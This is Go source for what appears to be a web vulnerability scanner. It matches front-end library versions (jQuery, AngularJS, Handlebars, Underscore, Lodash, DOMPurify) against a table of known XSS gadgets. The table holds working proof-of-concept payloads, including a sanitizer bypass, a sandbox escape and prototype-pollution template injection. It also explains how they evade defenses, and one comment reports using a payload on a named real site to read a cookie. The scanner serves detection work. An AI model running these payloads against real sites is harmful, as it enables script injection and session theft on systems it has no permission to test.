package scanner

import (
	"net/url"
	"sort"
	"strings"

	"github.com/r1s1226/rscan/internal/verify"
)

// Gadget 是某个前端库在特定版本区间上已知的可利用构造。
//
// 这是扫描器和顶级猎人之间最实的一道差距: 字符探针问的是"这个字符活没活",
// 而猎人问的是"这个库这个版本有什么已知的打法"。后者能在前者判定
// "防护有效"的地方继续往下走 —— 比如 jQuery 的那对 mXSS,
// 站点明明做了净化, 特定构造照样能重新变回可执行代码。
type Gadget struct {
	// Lib 与 Below: 该库低于这个版本时成立。
	Lib   string
	Below string
	// Sinks 是这个构造需要污点流到哪些接收点才谈得上利用。
	// 为空表示不挑接收点。
	Sinks []string
	// ID 是公开编号 (CVE 之类), 没有就留空。
	ID string
	// Payload 是给人手工验证用的构造。
	Payload string
	// Why 说明它为什么能成立, 报告里要讲清楚。
	Why string
	// NeedsPollution 为真时, 这条构造只在页面确实能被原型链污染的前提下成立。
	//
	// 分开标出来是必要的: 这类构造光看版本毫无意义 —— 库本身没有漏洞,
	// 是"读了一个没有默认值的可选参数"这件事在原型被污染之后变成了入口。
	// 不加这个条件就会对每一个用了 Underscore 的页面报一条,
	// 而其中绝大多数根本污染不了。
	NeedsPollution bool
}

// gadgets 是已知构造表。
//
// 只收"版本区间明确、构造可写出来"的条目。含糊的、需要特定业务配合的不收 ——
// 报出来人也没法验证, 只会变成噪声。
var gadgets = []Gadget{
	{
		Lib: "jQuery", Below: "3.5.0",
		Sinks:   []string{"jQuery.html", "jQuery.append", "jQuery.prepend", "jQuery.before", "jQuery.after", "jQuery.replaceWith", "jQuery.wrap", "jQuery.parseHTML"},
		ID:      "CVE-2020-11022 / CVE-2020-11023",
		Payload: "<style><style /><img src=x onerror=alert(1)>",
		Why: "Before 3.5.0, htmlPrefilter rewrites self-closing tags into tag pairs, " +
			"and the rewrite happens after sanitizing. So HTML that a sanitizer already judged safe " +
			"is turned back into an executable form when passed to these jQuery methods. " +
			"The key point: sanitizing on the site does not stop it, and the usual surviving-character check does not see it.",
	},
	{
		Lib: "jQuery", Below: "3.0.0",
		Sinks:   nil,
		Payload: "$(location.hash) form: #<img src=x onerror=alert(1)>",
		Why: "Before 3.0, any string passed to $() that starts with < (leading whitespace allowed) " +
			"is parsed as HTML and creates elements instead of being used as a selector. " +
			"Code that passes location.hash or similar straight to $() is therefore directly injectable.",
	},
	{
		Lib: "AngularJS", Below: "1.6.0",
		Sinks:   nil,
		Payload: "{{constructor.constructor('alert(1)')()}}",
		Why: "Before 1.6 the expression sandbox can be escaped. Any place on the page that evaluates user input as an expression " +
			"(interpolation, ng-bind and similar) can execute code directly. In 1.6 the sandbox was removed, " +
			"and the project stated it was never meant to be a security boundary.",
	},
	{
		Lib: "Handlebars", Below: "4.6.0",
		Sinks:   nil,
		ID:      "CVE-2019-20920",
		Payload: "{{#with}} in the template combined with prototype property access",
		Why:     "Template compilation allows prototype chain access, so a controllable template leads to arbitrary code execution.",
	},
	{
		Lib: "Underscore", Below: "1.13.7",
		Sinks:          nil,
		NeedsPollution: true,
		ID:             "same construction as lodash CVE-2021-23337",
		Payload:        "#__proto__[variable]={a=alert(document.domain)}",
		Why: "In _.template, settings = _.defaults({}, settings, _.templateSettings), " +
			"and templateSettings has no variable key, which callers usually do not pass either - " +
			"so settings.variable reads the polluted value through the prototype chain and goes unchanged into " +
			"the parameter list of new Function(settings.variable || 'obj', '_', source). " +
			"The usual ){...}// payload is rejected by V8 with Arg string terminates parameters early, " +
			"but a destructuring default {a=payload} gets around it: the parameter list is valid, and the object passed at call time " +
			"has no a property, so the default is evaluated. " +
			"What matters is that it runs before the function body - even if the template then fails on missing data, the payload has already run. " +
			"Tested on uniform.post.ch: a single URL fragment ran arbitrary JS and read a 334-character cookie.",
	},
	{
		Lib: "Lodash", Below: "4.17.21",
		Sinks:          nil,
		NeedsPollution: true,
		ID:             "CVE-2021-23337",
		Payload:        "#__proto__[variable]={a=alert(document.domain)}",
		Why: "_.template puts options.variable into the new Function parameter list without validation, " +
			"so with a polluted prototype this is arbitrary code execution. Same construction as the Underscore entry.",
	},
	{
		Lib: "DOMPurify", Below: "2.0.17",
		Sinks:   nil,
		Payload: "depends on the version; find the mXSS construction for the exact minor version",
		Why: "This version range has several sanitizer bypasses that were fixed later. If the site relies on it against XSS, " +
			"an outdated version is a gap in that defense - worth checking the public bypasses for this version.",
	},
}

// parseVersion 把版本串切成数字段, 忽略后面的预发布标记。
//
// 宽松处理: 取不出数字就当 0。版本串在真实页面上什么样都有
// (3.2.1、1.12.4-rc1、2.x), 严格解析只会白白丢掉判断机会。
func parseVersion(v string) []int {
	v = strings.TrimSpace(v)
	if i := strings.IndexAny(v, "-+ "); i >= 0 {
		v = v[:i]
	}
	parts := strings.Split(v, ".")
	out := make([]int, 0, 3)
	for i, p := range parts {
		if i >= 3 {
			break
		}
		n := 0
		for j := 0; j < len(p); j++ {
			if p[j] < '0' || p[j] > '9' {
				break
			}
			n = n*10 + int(p[j]-'0')
		}
		out = append(out, n)
	}
	for len(out) < 3 {
		out = append(out, 0)
	}
	return out
}

// versionBelow 判断 got 是否低于 want。
func versionBelow(got, want string) bool {
	// 版本不明时一律不判。
	//
	// 光查空串不够: "unknown"、"latest" 这类串会被解析成 0.0.0,
	// 而 0.0.0 低于任何版本号, 于是每条构造都命中 —— 等于对着一个
	// 根本没读出版本的库报"你有已知漏洞"。宁可漏掉线索,
	// 也不能出这种报告。所以要求它确实以数字开头。
	g := strings.TrimSpace(got)
	if g == "" || g[0] < '0' || g[0] > '9' {
		return false
	}
	a, b := parseVersion(got), parseVersion(want)
	for i := 0; i < 3; i++ {
		if a[i] != b[i] {
			return a[i] < b[i]
		}
	}
	return false
}

// MatchedGadget 是一条命中的构造, 带上实际观测到的版本。
type MatchedGadget struct {
	Gadget
	Version string
	// Page 是观测到这个库的页面。
	Page string
	// ReachedSink 是污点实际到达的接收点, 为空表示只匹配了版本、还没看到数据流。
	//
	// 两者的分量差很多: 版本命中只说明"这里有把钥匙",
	// 污点真的流到了对应的接收点才说明"锁也在那儿"。报告要分开讲。
	ReachedSink string
}

// matchGadgets 按库名和版本挑出命中的构造。
//
// polluted 说明这个页面是不是确实能被原型链污染。需要污染前提的构造
// 只在它为真时才算命中 —— 否则每一个用了 Underscore 的页面都会挨一条,
// 而其中绝大多数污染不了, 那就是纯噪声。
func matchGadgets(lib, version string, polluted bool) []Gadget {
	var out []Gadget
	for _, g := range gadgets {
		if !strings.EqualFold(g.Lib, lib) {
			continue
		}
		if g.NeedsPollution && !polluted {
			continue
		}
		if versionBelow(version, g.Below) {
			out = append(out, g)
		}
	}
	return out
}

// gadgetHitsSink 判断这条构造是否和某个接收点对得上。
func gadgetHitsSink(g Gadget, sink string) bool {
	if len(g.Sinks) == 0 {
		return false
	}
	for _, s := range g.Sinks {
		if strings.EqualFold(s, sink) {
			return true
		}
	}
	return false
}

// libSighting 是一次"某个页面上跑着某个库的某个版本"的观测。
type libSighting struct {
	Page, Lib, Version string
}

// noteLibs 记下一个页面上观测到的库版本。
//
// 只记录, 不在这里判定构造 —— 有一类构造 (原型链污染系) 的成立条件是
// "这个主机能不能被污染", 而那件事要等污染探测跑完才知道,
// 它排在这一步之后。所以判定推迟到出报告时做。
//
// 版本信息只在浏览器真的把页面跑起来之后才拿得到, 所以收集点在 DOM 扫描里。
func (s *Scanner) noteLibs(page string, libs []verify.LibVersion) {
	if len(libs) == 0 {
		return
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.gadgetSeen == nil {
		s.gadgetSeen = map[string]bool{}
	}
	for _, l := range libs {
		// 同一个库同一个版本在同一个主机上只记一次。一份脚本会被几十个
		// 页面引用, 不归并的话报告里全是重复。
		key := hostOnly(page) + "|" + l.Name + "|" + l.Version
		if s.gadgetSeen[key] {
			continue
		}
		s.gadgetSeen[key] = true

		// 不需要污染前提的构造当场判定 —— 后面污点流到接收点时
		// 要能跟它对上, 而那件事发生在这之后。
		for _, g := range matchGadgets(l.Name, l.Version, false) {
			s.gadgetHits = append(s.gadgetHits, MatchedGadget{
				Gadget: g, Version: l.Version, Page: page,
			})
		}
		// 需要污染前提的留到出报告时判定。
		s.libSightings = append(s.libSightings, libSighting{
			Page: page, Lib: l.Name, Version: l.Version,
		})
	}
}

// hostOnly 取出地址里的主机名, 取不出就返回原串。
func hostOnly(rawURL string) string {
	u, err := url.Parse(rawURL)
	if err != nil || u.Host == "" {
		return rawURL
	}
	return strings.ToLower(u.Host)
}

// noteGadgetSink 在污点真的流到某个接收点时, 把它和已命中的构造对上。
//
// 这一步是整件事的价值所在。光认出"这个页面用了有洞的 jQuery"只是线索;
// 污点确实流到了那个构造需要的接收点, 才说明钥匙和锁都在。
func (s *Scanner) noteGadgetSink(page, sink string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for i := range s.gadgetHits {
		if s.gadgetHits[i].ReachedSink != "" {
			continue
		}
		if gadgetHitsSink(s.gadgetHits[i].Gadget, sink) {
			s.gadgetHits[i].ReachedSink = sink
			s.gadgetHits[i].Page = page
		}
	}
}

// Gadgets 返回命中的已知构造, 数据流对上的排在前面。
func (s *Scanner) Gadgets() []MatchedGadget {
	s.mu.Lock()
	defer s.mu.Unlock()

	// 现在才判定: 污染探测已经跑完, 哪些主机能被污染是已知的了。
	out := append([]MatchedGadget(nil), s.gadgetHits...)
	for _, sight := range s.libSightings {
		if !s.pollutedHost(hostOnly(sight.Page)) {
			continue
		}
		for _, g := range matchGadgets(sight.Lib, sight.Version, true) {
			if !g.NeedsPollution {
				continue // 这一类在 noteLibs 里已经判过了, 别报两遍
			}
			out = append(out, MatchedGadget{
				Gadget: g, Version: sight.Version, Page: sight.Page,
			})
		}
	}
	sort.SliceStable(out, func(i, j int) bool {
		return out[i].ReachedSink != "" && out[j].ReachedSink == ""
	})
	return out
}
